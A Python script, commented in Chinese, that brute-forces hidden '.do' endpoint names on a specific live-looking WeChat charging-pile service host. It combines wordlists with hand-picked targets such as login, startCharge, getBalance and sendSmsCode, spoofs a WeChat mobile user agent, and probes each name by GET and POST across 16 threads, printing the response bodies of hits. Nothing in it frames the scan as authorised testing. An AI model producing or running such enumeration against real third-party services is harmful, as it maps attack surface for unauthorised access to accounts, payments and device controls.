"""组合词表爆破 cda-wx 下的 .do 接口名，GET+POST 各试一次，输出非404。"""
import itertools
import concurrent.futures
import urllib.request
import urllib.error

BASE = "http://wx.99cda.com/cda-wx/{}.do"
HEADERS = {"User-Agent": "Mozilla/5.0 (Linux; Android 12) Mobile MicroMessenger/8.0.42"}

verbs = ["get", "query", "find", "to", "go", "show", "load", "init", "list", "ajax", "do"]
nouns = ["Pile", "Device", "Charge", "Channel", "Port", "Bike", "Station", "Scan",
         "Charging", "Electric", "Plug", "Socket", "Gun"]
suffixes = ["", "Status", "Info", "Data", "List", "Page", "Index", "Detail", "ByQr", "ByCode"]

# 额外手工补充的高价值名字
extra = ["getServiceTelphone", "systemAccessHandler", "wxAuthorityHandler", "wb",
         "getPileStatus", "sendSmsCode", "login", "register", "getVerifyCode",
         "getOpenId", "getWxOpenId", "wxLogin", "bindUser", "getUserInfo",
         "getBalance", "getAccount", "startCharge", "stopCharge", "chargeStart",
         "getChargeRecord", "chargeRecord", "getDeviceByQr", "getPileByQr",
         "getPileInfo", "getPileDetail", "pileInfo", "pileDetail", "pileStatus",
         "getChannelStatus", "getPortStatus", "getStation", "getNearbyStation",
         "getDevStatus", "devStatus", "getRealTimeData", "realTimeData"]

names = set(extra)
for v, n, s in itertools.product(verbs, nouns, suffixes):
    # v + n(小写驼峰) + s
    names.add(v + n + s)
    names.add(v + n.lower() + s)

print(f"共 {len(names)} 个候选名")


def probe(name):
    url = BASE.format(name)
    results = []
    for method in ("GET", "POST"):
        req = urllib.request.Request(url + "?q=0400000000013703", headers=HEADERS, method=method)
        try:
            with urllib.request.urlopen(req, timeout=8) as resp:
                body = resp.read(600).decode("utf-8", "ignore")
                results.append((method, resp.status, len(body), body[:200]))
        except urllib.error.HTTPError as e:
            if e.code != 404:
                results.append((method, e.code, 0, ""))
        except Exception:
            pass
    return name, results


with concurrent.futures.ThreadPoolExecutor(max_workers=16) as ex:
    for name, results in ex.map(probe, names):
        for method, status, size, body in results:
            print(f"[{status}] {name}.do ({method}) len={size}")
            if status == 200:
                print(f"      BODY: {body}")
print("done")
